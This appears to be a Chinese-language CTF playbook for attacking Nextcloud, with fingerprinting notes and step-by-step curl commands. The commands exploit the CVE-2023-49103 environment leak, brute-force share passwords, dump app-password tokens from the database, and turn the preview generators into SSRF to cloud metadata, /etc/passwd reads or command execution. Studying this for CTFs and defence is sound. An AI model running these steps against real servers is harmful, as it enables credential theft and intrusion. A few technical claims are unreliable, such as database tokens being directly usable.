---
title: 'CTF Web - Nextcloud 文件平台漏洞'
categories: ["web"]
topics:
  - '指纹与版本判定（status.php、OCS capabilities、Cookie 命名）'
  - 'CVE-2023-49103：graphapi 的 GetPhpInfo 环境变量泄露'
  - 'WebDAV（/remote.php/dav）路径处理与分块上传'
  - '分享链接（/s/<token>）认证与密码爆破面'
  - '预览生成（ImageMagick/ffmpeg/Ghostscript）到命令执行读文件'
  - 'app 生态、config.php 与 data 目录下的日志/缓存利用'
signals:
  - '/status.php 返回 JSON 且含 "productname":"Nextcloud" 与 versionstring'
  - 'Set-Cookie 含 nc_sameSiteCookielax、nc_sameSiteCookiestrict 或 oc_sessionPassphrase'
  - "'PROPFIND /remote.php/dav/ 返回 401 且 WWW-Authenticate: Basic realm=\"Nextcloud\"'"
  - "'响应头含 X-Permitted-Cross-Domain-Policies: none 与 X-Robots-Tag: none'"
  - "'OCS 请求缺 OCS-APIRequest: true 时返回 statuscode 998 的 XML'"
  - '路径 /index.php/apps/files/、/apps/graphapi/、/core/preview 存在'
load_when: '目标出现上述信号、需要判断利用路线时加载本文'
---

# CTF Web - Nextcloud 文件平台漏洞

> **适用版本**：Nextcloud 22–30（Hub 3–7）、ownCloud 10.x 兼容分支；PHP 7.4–8.3；`graphapi` 相关问题集中在 25/26/27 的 2023 年版本
> **最后更新**：2026-12-13
> **覆盖**：指纹与版本、graphapi 信息泄露、WebDAV 路径与分块上传、分享链接、预览链 RCE、app 与配置面
> **参考**：Nextcloud 官方文档、Nextcloud Security Advisories、nextcloud/server 仓库、SabreDAV、RFC 4918

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Nextcloud 把版本号直接挂在 `/status.php` 上，这是同类产品里少见的「送分」行为；但它同时也是最容易被打错的平台——大量利用点依赖具体 app、具体存储后端和是否开了预览，光看主版本号并不够。

### 判读（看到 X 说明 Y）

- 看到 `/status.php` 返回 `{"installed":true,"maintenance":false,"needsDbUpgrade":false,"version":"29.0.0.2","versionstring":"29.0.0",...,"productname":"Nextcloud"}`，说明版本精确到 build，可直接对 advisory。
- 看到 `Set-Cookie: nc_sameSiteCookielax=true; ...; nc_sameSiteCookiestrict=true`，说明 Nextcloud 22+ 的 SameSite Cookie 机制启用，老版本只有 `oc_sessionPassphrase`。
- 看到 `oc_sessionPassphrase=...`（URL 编码的长串），说明会话加密口令，可用于判断版本区间与是否开了 `session_lifetime` 调整。
- 看到 `PROPFIND /remote.php/dav/` 返回 `401` 且 `WWW-Authenticate: Basic realm="Nextcloud"`，说明 WebDAV 端点存活且未做匿名放行。
- 看到 `/remote.php/webdav/` 返回 401（而不是 404），说明兼容层保留，`dav` app 版本较老但没有被裁掉。
- 看到 `/ocs/v1.php/cloud/capabilities` 不带 `OCS-APIRequest: true` 时返回 `statuscode 998` 的 XML，说明 OCS 严格模式，后续所有 OCS 调用都要带头。
- 看到登录页含 `data-requesttoken`、`__Host-nc_sameSiteCookie` 与 `login-form`，说明是 25+ 的新登录模板；老版是 `#login` + `remember_login`。
- 看到 `/index.php/apps/files/` 302 到 `/login?redirect_url=/index.php/apps/files/`，说明文件应用启用且需要会话，匿名不可见。
- 看到 `/apps/graphapi/` 路径存在，说明 2023 年的 graphapi 信息泄露可以利用，优先打 `/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php`。
- 看到响应头 `X-Permitted-Cross-Domain-Policies: none`、`X-Robots-Tag: none`、`X-Frame-Options: SAMEORIGIN`，说明安全中间件在位，`/s/` 分享页也会带同样头，可用来区分「Nextcloud 本身」与「前置反代」。

### 决策（看到 X → 下一步做什么）

- `/status.php` 版本落在 25/26/27 的 2023 年区间 → 先试 graphapi 的 `GetPhpInfo.php`，一次拿环境变量（数据库、对象存储、SMTP 凭据）。
- WebDAV 可达且拿到任意账户 → 用 `PUT`/`MOVE` 遍历 `files/`，找 `config/`、`apps/` 是否被挂载为外部存储。
- 上传点存在且开了预览 → 传 SVG/PDF/视频，观察 `/core/preview` 的响应时间与错误，判断 ImageMagick/ffmpeg 是否在跑。
- 只有分享链接 → 枚举 `/s/<token>` 的 `password` 爆破与 `?direct=1` 直达，再试 `public.php/webdav` 的 token 登录。
- 拿到管理员会话 → `occ` 不可用（无 SSH）时走 `config.php` 与 `appdata_<instanceid>` 的缓存，找可写的 app 目录做持久化。
- 目标有 `files_external` → 配一个 `ftp://` 或 `smb://` 后端指内网，把 SSRF 变成端口探测/文件读取。
- 全站 401 且无有效账号 → 转 `status.php` 版本比对 + 弱口令（`admin/admin` 在 CTF 环境很常见），不要死磕未授权 CVE。

### 补测清单（按序执行，命中即止）

1. `curl -s https://target/status.php`，记 `versionstring` 与 `edition`。
2. `curl -sI https://target/login`，看 Cookie 组合与安全头。
3. `curl -s -X PROPFIND -H 'Depth: 0' https://target/remote.php/dav/ -i | head -20`。
4. `curl -s -H 'OCS-APIRequest: true' 'https://target/ocs/v1.php/cloud/capabilities?format=json'`。
5. `curl -s -o /dev/null -w '%{http_code}\n' 'https://target/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php'`。
6. `curl -s -o /dev/null -w '%{http_code}\n' https://target/s/AAAAAAA`，确认分享路由是否给 404 还是 302。
7. `curl -s 'https://target/core/preview?fileId=1&x=64&y=64' -o /dev/null -w '%{http_code}\n'`。
8. `curl -s https://target/.well-known/webfinger?resource=acct:admin@target`，部分版本会泄露用户存在性。

## 核心知识点

### 指纹、版本与 OCS

- 版本判定首选 `/status.php`：返回 `installed`、`maintenance`、`version`（四位 build）、`versionstring`（三段）、`edition`、`productname`、`product`，无需认证。
- 次选 `/ocs/v1.php/cloud/capabilities?format=json`（需 `OCS-APIRequest: true`），返回 `version.major/minor/micro/string`、`capabilities.core`、`capabilities.files`、`capabilities.theming`。
- `productname` 在改版后仍为 `Nextcloud`，但 `edition` 会区分 `Community`/`Enterprise`；企业版有额外 app（`admin_audit`、`workflow_script`）。
- 登录页指纹：`data-requesttoken`（CSRF token）、`__Host-nc_sameSiteCookie`、`#body-login`、`login-form`；22 之前是 `#login` + `remember_login`。
- Cookie 指纹：`nc_sameSiteCookielax`/`nc_sameSiteCookiestrict` 为 22+；`oc_sessionPassphrase` 全版本都有，值是 `urlencode` 的随机串。
- 版本升级提示：`/index.php/settings/admin/overview`（需管理员）会显示可升级版本；匿名侧只能靠 `status.php` 与静态资源 `?v=` 后缀。
- `theming` app 启用时 `/apps/theming/img/background` 等路径可读，且登录页颜色被改，`/status.php` 不受影响。
- 反向识别：`/nextcloud/` 子目录部署时所有路径带前缀，`status.php` 变成 `/nextcloud/status.php`，先 `curl -sI` 看 302 的 `Location`。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 未认证 | `status.php` 200，`/login` 200 | 版本比对 + 弱口令 + graphapi |
| 有账户 | WebDAV 401 后 Basic 认证成功 | `PROPFIND` 遍历、上传、分享枚举 |
| 有管理员 | `/settings/admin` 200 | `config.php`、`occ`、app 安装 |
| 容器化 | `/status.php` 的 `version` 与镜像 tag 对应 | 按镜像找已知 CVE |

### CVE-2023-49103：graphapi 环境变量泄露

- 组件：`graphapi` app（随 25/26/27 部分版本打包），其 `vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php` 被保留在 Web 可访问路径下。
- 路径：`/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php`；直接请求返回 `phpinfo()` 输出，无需认证。
- 泄露内容：`$_ENV`/`$_SERVER` 中的 `NC_*`、`MYSQL_*`、`REDIS_*`、`SMTP_*`、对象存储的 AK/SK、`NEXTCLOUD_ADMIN_PASSWORD`（容器部署常见）。
- 判据：响应含 `PHP Version`、`phpinfo()` 表格且出现 `Environment` 段即确认；返回 404 说明 app 未装或已修。
- 修复：官方在 2023-11 的安全版本中移除该测试文件（建议升级到 27.1.0 / 26.0.7 / 25.0.12 一线）。
- 常被忽略的变体：同一 vendor 目录下的 `tests/` 还可能有 `GetPhpInfo.php` 之外的调试脚本，`/apps/graphapi/vendor/` 可目录遍历时全部拉一遍。
- 后利用：拿到 `MYSQL_PASSWORD` 后连库取 `oc_users`（密码为 bcrypt）、`oc_authtoken`（可直接当 app password 用）。
- 该 CVE 已被在野利用，判断「是否被利用过」看 `data/nextcloud.log` 是否出现 `GetPhpInfo` 的访问行。

```bash
curl -s 'https://target/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php' \
  | grep -iE 'NEXTCLOUD|MYSQL|REDIS|SMTP|AWS_' | head -20
```

### WebDAV 路径处理与分块上传

- 端点：`/remote.php/dav/files/<user>/<path>`（新）、`/remote.php/webdav/<path>`（兼容）；两者都走 SabreDAV，方法集 `PROPFIND/PROPPATCH/MKCOL/PUT/MOVE/COPY/DELETE/REPORT`。
- 认证：Basic（用户名 + 密码或 app password）；`Authorization: Basic base64(user:app-password)`，app password 在 `/settings/user/security` 生成，**不触发 2FA**。
- 公共分享：`/public.php/webdav`，用户名是分享 token，密码是分享密码（空密码时用 `token:`）；也支持 `?token=` 形式。
- 路径规范化：`%2e%2e%2f`、`..%2f`、`%252e%252e%252f` 在 PHP 层被 `urldecode` 一次，SabreDAV 再做一次 `normalizePath`；双层编码可探测「哪一层做了清洗」。
- 空路径/尾斜杠：`/remote.php/dav/files/admin/` 与 `/remote.php/dav/files/admin` 行为不同，后者常 301，前者才是集合。
- 分块上传（v2）：`PUT /remote.php/dav/uploads/<user>/<transfer-id>/<n>` 逐块上传，最后 `MOVE` 到 `/remote.php/dav/files/<user>/<path>`，需 `Destination` 头与 `OC-Total-Length`。
- 分块上传（v1，老版本）：`PUT` 带 `OC-Chunked: 1` 与 `OC-Chunk-Size`，服务端拼装；老版对 chunk 序号不做校验，可覆盖已有文件片段。
- `PROPFIND` 的 `Depth: infinity` 在大目录被禁（`enablePropfindDepthInfinity`），返回 403；改用 `Depth: 1` 逐层爬。
- 上传后执行：`files/` 目录默认不解析 PHP；只有外部存储挂到 web 根、或 `apps/` 可写时才谈执行，否则退化为存储型 XSS/下载。
- 覆盖写：`MOVE`/`COPY` 的 `Overwrite: T` 可覆盖 `config/config.php`（若挂载点权限允许），这是把「任意文件写」变成「改配置」的关键。

```bash
# 未认证探测 + 已认证遍历
curl -s -X PROPFIND -H 'Depth: 1' https://target/remote.php/dav/files/ -i | head -30
curl -s -u 'admin:app-password' -X PROPFIND -H 'Depth: 1' \
  https://target/remote.php/dav/files/admin/ | grep -o '<d:href>[^<]*' | head -20
# 分块上传后 MOVE 落盘
curl -s -u 'admin:pw' -T chunk0 -X PUT \
  https://target/remote.php/dav/uploads/admin/12345/0
curl -s -u 'admin:pw' -X MOVE -H 'Destination: /remote.php/dav/files/admin/x.bin' \
  -H 'OC-Total-Length: 1234' https://target/remote.php/dav/uploads/admin/12345/.file
```

### 分享链接与密码认证

- 公开分享：`/s/<token>`；`token` 是 15 位左右的字母数字（老版 8 位），可爆破但价值低，优先找泄露在页面里的链接。
- 密码保护：`POST /s/<token>/authenticate`，表单字段 `password`；老版本无速率限制，可直接 `ffuf` 跑字典，命中后 `Set-Cookie: oc_sessionPassphrase` 变化。
- 直达下载：`/s/<token>/download?path=/&files=x`；`?direct=1` 让下载走 `Content-Disposition: attachment`，绕过预览页的 CSRF 校验。
- 文件夹分享支持 `?path=` 穿越子目录，`files=` 支持多选；老版本对 `path` 的 `../` 清洗不严，可越权读同级目录。
- `sharing.enable_share_accept`/`sharing.force_share_accept` 影响未登录可见性；管理员禁用后 `/s/` 仍返回 404 而非 403，便于判断策略。
- 分享 token 会写入 `oc_share` 表（`token` 列），拿到数据库即可反查全部有效分享，不必爆破。
- 文件公开分享的缩略图走 `/s/<token>/preview`，可能触发预览链（见下节），是「无账号也能打预览」的入口。

### 预览生成链：ImageMagick、ffmpeg 与 Ghostscript

- 预览入口：`/core/preview?fileId=<id>&x=1024&y=1024&a=1`、`/index.php/apps/files/api/v1/thumbnail/<w>/<h>/<path>`、分享页 `/s/<token>/preview`。
- 生成器配置：`config.php` 的 `enabledPreviewProviders`（如 `OC\Preview\Image`、`OC\Preview\Movie`、`OC\Preview\PDF`、`OC\Preview\SVG`、`OC\Preview\Office`）。
- ImageMagick 路径：`OC\Preview\Image` 用 `Imagick` 读原图；若 `policy.xml` 未限制 `MSL`/`MVG`/`EPHEMERAL`/`URL`，`msl:` 与 `svg:` 委托可读本地文件甚至执行。
- 上传点：普通用户上传 `.svg`、`.tif`、`.mvg` 后请求缩略图即可触发；`Imagick::setImageFormat` 前的 `readImage` 是委托执行点。
- ffmpeg 路径：`OC\Preview\Movie` 调用 `ffmpeg -i <file> -frames:v 1`；老版本把文件名拼进 shell，文件名里的 `;`/`$()` 可注入（新版用 `escapeshellarg`）。
- ffmpeg 协议：即使命令注入被修，`concat:`、`subfile:`、`http:` 协议仍可利用——上传 `.m3u8` 指向内网 `http://169.254.169.254/` 做 SSRF。
- Ghostscript：`OC\Preview\PDF` 老版走 `gs` 委托，`%pipe%` 与 `-.dSAFER` 缺失时的 PostScript `(%pipe%id) (r) file` 可执行命令。
- 判据：请求预览后 `nextcloud.log` 出现 `ImageMagick`/`ffmpeg` 的 stderr，或响应时间从 50ms 抬到数秒；下载到的缩略图尺寸异常（0×0）说明委托失败但已尝试。
- 缓存：预览图存 `data/<user>/thumbnails/`，可被后续 `GET` 直接读，包含未授权文件的缩略图时是信息泄露点。

### app 生态、config.php 与 data 目录

- `config/config.php` 关键项：`instanceid`、`secret`、`passwordsalt`、`datadirectory`、`dbtype/dbhost/dbname/dbuser/dbpassword`、`trusted_domains`、`overwrite.cli.url`、`mail_smtp*`、`objectstore` 凭据。
- `secret` 是会话/加密的基础，泄露后可伪造 `oc_sessionPassphrase` 与签名 URL；`passwordsalt` 参与密码哈希，泄露不直接给明文但便于离线字典。
- `data/nextcloud.log` 默认在 `datadirectory` 下，JSON 行格式（`reqId`、`level`、`app`、`message`、`user`），可达时是最快的「谁来过、报了什么错」证据。
- `data/appdata_<instanceid>/preview/` 是预览缓存，`data/<user>/files/` 是用户文件本体；`data/` 一般被 nginx 拒绝访问，但子目录泄漏（`/data/` → 403 vs 404）可判断路径。
- app 目录：`apps/`（随包）与 `apps-external/`（应用商店安装）；`appinfo/info.xml` 里有 `<version>`，是打 app CVE 的版本依据。
- `occ` 命令：`php occ app:list`、`occ config:list system`、`occ user:list`、`occ maintenance:mode --on`；无 shell 时通过 `workflow_script`/`files_external` 间接触发。
- `trusted_domains` 限制 Host 头，命中未列出的域名返回 `Access through untrusted domain` 页面，可用于确认 `overwrite.cli.url` 与真实域名的差异。
- `updater/` 目录（web 升级器）在部分部署保留，`/updater/` 可访问时能看升级日志与备份路径，甚至触发 `occ upgrade`。

## 攻击链与解题流程

### Step 1 版本与攻击面收敛

**目的**：用匿名可达的 `status.php` + Cookie 指纹把版本精确到 build，决定打 graphapi 还是预览链。
**命令**：
```bash
curl -s https://target/status.php | tee status.json
python3 -c "import json;d=json.load(open('status.json'));print(d['versionstring'],d['version'],d.get('edition'))"
curl -sI https://target/login | grep -iE 'set-cookie|x-|server'
curl -s -X PROPFIND -H 'Depth: 0' https://target/remote.php/dav/ -o /dev/null -w '%{http_code}\n'
```
**失败分支**：`status.php` 404 时试 `/nextcloud/status.php`、`/owncloud/status.php`；返回 HTML 登录页说明被反代改写，改用 Cookie 名与 `/ocs/v2.php/cloud/capabilities` 判断。

### Step 2 无认证信息面（graphapi / 分享 / 日志）

**目的**：在不拿账号的前提下，尽量把凭据与文件列表拿到。
**命令**：
```bash
curl -s 'https://target/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php' -o phpinfo.html -w '%{http_code}\n'
grep -oE 'NEXTCLOUD_[A-Z_]+|MYSQL_[A-Z_]+|SMTP_[A-Z_]+' phpinfo.html | sort -u
curl -s -o /dev/null -w '%{http_code}\n' https://target/s/AAAAAAAAAAAAAAA
curl -s https://target/.well-known/webfinger?resource=acct:admin@target
```
**失败分支**：graphapi 404 时枚举 `/apps/<app>/vendor/`、`/apps/<app>/tests/`；分享 token 猜不中时从 `status.php` 的 `edition` 判断是否企业版，转 Step 3 拿账号。

### Step 3 拿账号（弱口令 / 泄露的 app password / 数据库）

**目的**：获得可走 WebDAV 的会话或 app password，进入文件面。
**命令**：
```bash
curl -s -X POST https://target/login -d 'user=admin&password=admin' -c jar.txt -o /dev/null -w '%{http_code}\n'
curl -s -b jar.txt https://target/index.php/apps/files/ -o /dev/null -w '%{http_code}\n'
# 有数据库凭据时直接查 app password
mysql -h db -u nextcloud -p'PW' nextcloud -e "select uid,token,password from oc_authtoken limit 5;"
```
**失败分支**：登录页有 CSRF `requesttoken` 时先 GET 再带 `requesttoken` 提交；2FA 开启则改走 app password（`oc_authtoken` 里的 `token` 即明文可用）；全失败回 Step 2 找 `config.php` 备份。

### Step 4 文件面操作（遍历 / 写入 / 分享）

**目的**：从「能登录」变成「能读指定文件、能写指定位置」。
**命令**：
```bash
curl -s -u "admin:$PW" -X PROPFIND -H 'Depth: 1' https://target/remote.php/dav/files/admin/ \
  | grep -o '<d:href>[^<]*' | sed 's/<d:href>//' | head -30
curl -s -u "admin:$PW" -T payload.svg https://target/remote.php/dav/files/admin/p.svg -o /dev/null -w '%{http_code}\n'
curl -s -u "admin:$PW" -X POST https://target/ocs/v2.php/apps/files_sharing/api/v1/shares \
  -H 'OCS-APIRequest: true' -d 'path=/p.svg&shareType=3'
```
**失败分支**：`PUT` 403 时看是否 `files` 应用只读（`readonly` 配置）或配额满；`PROPFIND` 403 时降 `Depth: 0` 逐目录爬；分享被禁用则改 `/public.php/webdav` 的 token 形式。

### Step 5 预览链利用与落点验证

**目的**：把上传的文件变成「读本地文件/打内网」的能力，并证明可重复。
**命令**：
```bash
# 触发 ImageMagick 委托（SVG 内嵌 msl/外部实体视 policy 而定）
curl -s -u "admin:$PW" 'https://target/core/preview?fileId=<id>&x=256&y=256&a=1' -o p.png -w '%{http_code}\n'
# ffmpeg 协议 SSRF：上传 m3u8 指向内网
printf '#EXTM3U\n#EXT-X-MEDIA-SEQUENCE:0\nhttp://169.254.169.254/latest/meta-data/\n' > s.m3u8
curl -s -u "admin:$PW" -T s.m3u8 https://target/remote.php/dav/files/admin/s.m3u8
curl -s -u "admin:$PW" 'https://target/core/preview?fileId=<id2>&x=64&y=64'
```
**失败分支**：`policy.xml` 拦 `MSL` 时改试 `SVG`+`xlink:href` 读文件、`PDF`+Ghostscript；ffmpeg 被禁协议时试 `concat:` 本地文件拼接读 `/etc/passwd`；全失败回 Step 4 走「写 config.php 改 `trusted_domains`/`mail_smtp`」路线。

## 常见变体与绕过

- **子目录部署**：所有路径带 `/nextcloud` 前缀；判据是 `/status.php` 404 而 `/nextcloud/status.php` 200。
- **反向代理剥离 Cookie**：`nc_sameSiteCookie*` 被反代删掉；判据是 `oc_sessionPassphrase` 仍在而 SameSite 头缺失，说明中间层改写。
- **app password 免 2FA**：开了 TOTP 仍可用 `oc_authtoken.token` 登录；判据是带 app password 的 `PROPFIND` 返回 207 而密码登录返回 401。
- **公共分享仅密码**：`/s/<token>` 直接 302 到 `/s/<token>/authenticate`；判据是 `GET` 无 `Set-Cookie` 变化，`POST password` 后才下发会话。
- **`files_external` SSRF**：管理员可配 `ftp://`/`smb://`/`webdav://` 外部存储指内网；判据是新建存储后 `/apps/files_external` 出现内网主机名，且 `PROPFIND` 会回连。
- **预览缓存投毒**：先上传同名文件触发预览，再删除源文件，缩略图仍可读；判据是 `data/appdata_*/preview` 时间戳新于源文件。
- **`OC-Chunked` 老式分块**：服务端不校验 chunk 序号，可只传最后一块覆盖已有文件；判据是 `PUT` 带 `OC-Chunked: 1` 后目标文件大小变为单块大小。
- **`trusted_domains` 绕过**：`Host: localhost` 或 IP 直连时命中白名单；判据是换 Host 后 `Access through untrusted domain` 消失。
- **`occ` 间接执行**：`workflow_script` app 的 `occ workflow:execute` 或 `files_antivirus` 的 `occ` 挂载；判据是 `appdata` 下出现脚本执行日志。
- **升级器暴露**：`/updater/` 可访问时能读 `updater.log` 与备份目录；判据是 `/updater/index.php` 返回 200 而非 403。
- **WebDAV 大小写**：`/remote.php/DAV/`、`/Remote.php/dav` 在部分反代规则下不被拦；判据是大小写变体返回 401 而小写返回 403。

## 工具与脚本模板

- `curl -s https://target/status.php`：版本判定第一优先，无认证。
- `curl -sI https://target/login`：Cookie 组合与安全头，判断版本区间与反代改写。
- `curl -s -X PROPFIND -H 'Depth: 1' -u user:pw https://target/remote.php/dav/files/user/`：目录遍历，`207` 为成功。
- `cadaver https://target/remote.php/dav/files/user/`：交互式 WebDAV 客户端，适合手工 `put`/`mkcol`。
- `rclone lsd nextcloud: --nextcloud-url https://target --user u --pass pw`：批量同步与枚举，验证权限边界。
- `davfs2` 挂载后 `find`：把 WebDAV 当本地盘，适合大批量拉取。
- `curl -s -H 'OCS-APIRequest: true' 'https://target/ocs/v1.php/cloud/users?format=json'`：列用户（需管理员）。
- `curl -s -u u:p -X POST https://target/ocs/v2.php/apps/files_sharing/api/v1/shares -H 'OCS-APIRequest: true' -d 'path=/&shareType=3'`：创建公开分享。
- `ffuf -u https://target/s/FUZZ -w tokens.txt -mc 200,302`：分享 token 爆破（低价值，谨慎）。
- `nuclei -u https://target -t http/cves/2023/CVE-2023-49103.yaml`：graphapi 检测（模板存在性依版本）。
- `php occ app:list`、`php occ config:list system`：有 shell 时的最快信息面。
- `jq . status.json` 与 `grep -c '"level":3' data/nextcloud.log`：把版本与错误日志结构化。

最小验证脚本（依赖 `requests`，只读探测版本、匿名面与 WebDAV）：

```python
import json, sys, requests
B = sys.argv[1].rstrip('/')
s = requests.Session(); s.verify = False
r = s.get(f'{B}/status.php', timeout=10)
try:
    d = r.json()
    print('ver', d.get('versionstring'), d.get('version'), 'edition', d.get('edition'))
except Exception:
    print('status.php', r.status_code, 'not json')
ck = s.cookies.get_dict()
print('cookies', sorted(ck.keys()))
print('hdr', {k: v for k, v in r.headers.items() if k.lower().startswith('x-')})
p = s.post(f'{B}/remote.php/dav/', data='', timeout=10,
           headers={'Depth': '0'})
print('propfind', p.status_code, p.headers.get('WWW-Authenticate'))
g = s.get(f'{B}/index.php/apps/graphapi/vendor/microsoft/microsoft-graph/tests/GetPhpInfo.php',
          timeout=10)
print('graphapi', g.status_code, 'phpinfo' in g.text.lower())
c = s.get(f'{B}/ocs/v1.php/cloud/capabilities?format=json', timeout=10)
print('ocs-no-header', c.status_code, '998' in c.text)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `/status.php` 404 | 子目录部署或被反代禁用 | 试 `/nextcloud/status.php`、`/owncloud/status.php` |
| OCS 返回 998 | 缺 `OCS-APIRequest: true` 头 | 所有 OCS 请求统一加头，含 `format=json` |
| WebDAV 401 但密码正确 | 用了登录密码而 2FA 开启 | 改用 app password（`oc_authtoken.token`） |
| `PUT` 返回 403 | 配额满、文件只读或 `files` app 被禁 | 换目录、看 `nextcloud.log` 的具体异常 |
| 预览 404 | 该类型未在 `enabledPreviewProviders` | 换 SVG/PNG/MP4 中已启用的类型 |
| graphapi 404 | app 未装或已修版本 | 枚举 `/apps/*/vendor/` 找同类调试文件 |
| 分享页 404 而非 403 | 分享被删/禁用策略 | 从 `oc_share` 表反查有效 token |
| `trusted_domains` 报错 | Host 不在白名单 | 用 IP 或 `localhost` 试，或改 `config.php`（有写权限时） |

- 验证：`status.php` 的 `version` 与 advisory 的影响区间严格匹配，才算版本可利用；`versionstring` 相同不代表 build 相同。
- 验证：graphapi 响应含 `phpinfo()` 的 `Environment`/`PHP Variables` 段，才算信息泄露成立；只有 200 可能是 404 页面伪装。
- 验证：`PROPFIND` 返回 `207 Multi-Status` 且 XML 里有 `<d:href>`，才算有读权限；401/403 都不算。
- 验证：上传文件后 `HEAD`/`PROPFIND` 能看到新 `getcontentlength`，才算写入成功；`PUT` 201 也可能只是创建了 0 字节占位。
- 验证：预览链要看到 `nextcloud.log` 里对应 `app: preview` 的 error 行或缩略图内容变化，才算触发；只看响应时间不够。

## 进阶方向

- `GetPhpInfo.php` 在 25/26/27 的具体打包路径差异：对比各 tag 的 `apps-external/graphapi/composer.json`，确认 `tests/` 是否随 `--no-dev` 被裁。
- SabreDAV 的 `normalizePath` 与 PHP `urldecode` 顺序：构造三层编码矩阵，测出哪一层先解码、能否写出 `..%252f` 到上级。
- 分块上传 v2 的 `transfer-id` 预测：观察是否为递增/可枚举，验证能否劫持他人未完成的上传。
- ImageMagick `policy.xml` 的默认策略矩阵：在 Debian/Ubuntu 官方镜像与 Nextcloud 官方镜像上分别测 `MSL`/`URL`/`EPHEMERAL`/`SVG` 的可达性。
- ffmpeg 协议的 SSRF 面：验证 `concat:`、`subfile:`、`tcp:`、`http:` 在 `enabledPreviewProviders` 含 `Movie` 时的可达内网范围。
- `oc_authtoken` 的 token 与 `password` 字段关系：验证能否用数据库里的 token 直接构造可用 app password（含 `token_auth_enforced` 场景）。
- `trusted_domains` + `overwritehost` 的组合绕过：验证 Host 头污染能否让绝对 URL（邮件、分享链接）指向攻击者域。
- 容器镜像层里的残留：在 `docker save` 后翻 `apps-external/*/tests/` 与 `config/` 备份，找官方镜像里被打包进去的调试文件。

## 参考来源

- Nextcloud 官方管理员文档：https://docs.nextcloud.com/server/latest/admin_manual/ （访问于 2026-12-13）
- Nextcloud 安全公告页：https://nextcloud.com/security/ （访问于 2026-12-13）
- nextcloud/server 源码仓库：https://github.com/nextcloud/server （访问于 2026-12-13）
- Nextcloud 安全公告仓库：https://github.com/nextcloud/security-advisories （访问于 2026-12-13）
- SabreDAV 官方文档（WebDAV 实现）：https://sabre.io/dav/ （访问于 2026-12-13）
- RFC 4918（WebDAV 协议）：https://datatracker.ietf.org/doc/html/rfc4918 （访问于 2026-12-13）
- ImageMagick 安全策略文档：https://imagemagick.org/script/security-policy.php （访问于 2026-12-13）
- Nextcloud 在 HackerOne 的项目页：https://hackerone.com/nextcloud （访问于 2026-12-13）
